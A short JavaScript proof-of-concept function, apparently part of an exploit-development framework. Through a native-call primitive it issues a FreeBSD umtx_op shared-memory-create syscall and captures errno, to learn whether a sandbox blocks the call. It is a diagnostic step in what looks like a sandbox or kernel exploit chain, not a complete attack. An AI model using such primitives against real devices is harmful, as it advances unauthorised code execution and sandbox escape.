// Single-syscall UMTX_OP_SHM create + errno capture.
//
// UMTX_OP_SHM = 25 in the FreeBSD 11+ op table. The previous op-25 run returned
// -1; adding errno() immediately after the syscall tells us whether the
// sandbox denied the shm object (EPERM/EACCES) or the op/arguments are wrong
// (EINVAL/EFAULT/ESRCH).
function poc_run() {
  const key = malloc(8);
  return [
    {
      rax: SYSCALL.umtx_op,
      address: native_context.targets.syscall_wrapper,
      args: [0, 25, 1, key, 0],
      tag: 'umtx_shm_creat',
    },
    { address: native_context.targets.errno_fn, args: [], tag: 'errno' },
  ];
}
